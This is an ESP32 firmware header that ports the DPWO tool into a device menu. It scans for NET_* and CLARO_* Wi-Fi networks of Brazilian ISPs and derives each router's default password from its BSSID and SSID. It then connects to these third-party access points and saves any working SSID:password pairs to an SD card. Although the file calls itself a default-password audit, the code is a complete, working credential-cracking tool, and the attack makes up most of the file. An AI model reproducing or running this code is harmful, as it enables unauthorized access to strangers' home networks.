/*
 * dpwo.h - DPWO proc ("default password" audit for Brazilian ISP APs)
 *
 * Port of DPWO for ESP32 by pr3y (original: https://github.com/caioluders/DPWO),
 * as shipped in pr3y/bruce_old, adapted to the n0xa process/menu system:
 *  - scans for NET_* / CLARO_* SSIDs and tries the vendor default
 *    password derived from BSSID+SSID (logic unchanged from the original);
 *  - credentials that work are appended to /dpwoCreds.txt on SD via
 *    nemo's appendToFile() (sd.h API is identical to bruce's);
 *  - exit via check_next_press() -> WiFi menu (proc 12); the original
 *    looped rescanning forever with no way out.
 *
 * Known original quirks kept intentionally (documented, not hidden):
 *  - connection attempt uses a fixed delay(2000) then a single status
 *    check that bails out via return inside the while condition;
 *  - std::regex is heavy on ESP32 (flash) - same trade-off as bruce.
 */
#pragma once

#include <WiFi.h>
#include <regex>

#define DPWO_SD_CREDS_PATH "/dpwoCreds.txt"

static int dpwo_ap_scanned = 0;

static void dpwo_parse_bssid(char *bssid_without_colon, const char *bssid) {
  int j = 0;
  for (size_t i = 0; i < strlen(bssid); ++i) {
    if (bssid[i] != ':') {
      bssid_without_colon[j++] = bssid[i];
    }
  }
  bssid_without_colon[j] = '\0';
}

static void dpwo_try_ap(int i, bool append_ssid_suffix) {
  char bssid_without_colon[18];
  dpwo_parse_bssid(bssid_without_colon, WiFi.BSSIDstr(i).c_str());
  Serial.println("MAC addr");
  Serial.println(bssid_without_colon);

  char *bssid_ready = bssid_without_colon + 4;
  bssid_ready[strlen(bssid_ready) - 2] = '\0';
  if (append_ssid_suffix) {
    int ssid_length = WiFi.SSID(i).length();
    if (ssid_length >= 2) {
      String last_two = WiFi.SSID(i).substring(ssid_length - 2);
      strcat(bssid_ready, last_two.c_str());
    } else {
      Serial.println("ERROR");
      return;
    }
  }

  WiFi.begin(WiFi.SSID(i).c_str(), bssid_ready);
  // TODO: Dont depend on delays and compare the wifi status other way :P
  delay(2000);
  while (WiFi.status() != WL_CONNECTED) {
    Serial.println("\nNOPE");
    WiFi.disconnect();
    return;
  }
  Serial.println("\nWiFi Connected");
  WiFi.disconnect();
#if defined(SDCARD)
  appendToFile(SD, DPWO_SD_CREDS_PATH, String(WiFi.SSID(i) + ":" + bssid_ready).c_str());
  Serial.println("\nWrote creds to SD");
#endif
  DISP.setTextSize(TINY_TEXT);
  DISP.setTextColor(GREEN, BGCOLOR);
  DISP.println(String(WiFi.SSID(i) + ":" + bssid_ready).c_str());
  DISP.setTextColor(FGCOLOR, BGCOLOR);
}

void dpwo_setup() {
  rstOverride = true;
  DISP.fillScreen(BGCOLOR);
  DISP.setTextSize(SMALL_TEXT);
  DISP.setCursor(0, 0);
  DISP.printf("DPWO-ESP32! Scanning...\n");
  DISP.setTextColor(FGCOLOR, BGCOLOR);

  Serial.println("Scanning for DPWO...");
  WiFi.mode(WIFI_STA);
  dpwo_ap_scanned = WiFi.scanNetworks();
  Serial.println(dpwo_ap_scanned);
}

void dpwo_loop() {
  if (check_next_press()) {
    WiFi.disconnect();
    WiFi.mode(WIFI_OFF);
    rstOverride = false;
    isSwitching = true;
    current_proc = 12; // WiFi menu
    delay(100);
    return;
  }

  if (dpwo_ap_scanned == 0) {
    DISP.println("no networks found");
  } else {
    //TODO: Add different functions to match Copel and Vivo regex on SSID also
    std::regex net_regex("NET_.*");
    std::regex claro_regex("CLARO_.*");

    for (int i = 0; i < dpwo_ap_scanned; ++i) {
      if (std::regex_search(WiFi.SSID(i).c_str(), net_regex)) {
        dpwo_try_ap(i, true);
        Serial.println("NET SSID");
      } else if (std::regex_search(WiFi.SSID(i).c_str(), claro_regex)) {
        dpwo_try_ap(i, false);
        Serial.println(WiFi.SSID(i));
        Serial.println("CLARO SSID");
      } else {
        Serial.println("not vuln");
        Serial.println(WiFi.SSID(i));
      }
    }
  }

  Serial.println("scanning again");
  dpwo_ap_scanned = WiFi.scanNetworks();
  DISP.println("======");
  DISP.println("Next: Exit");
}
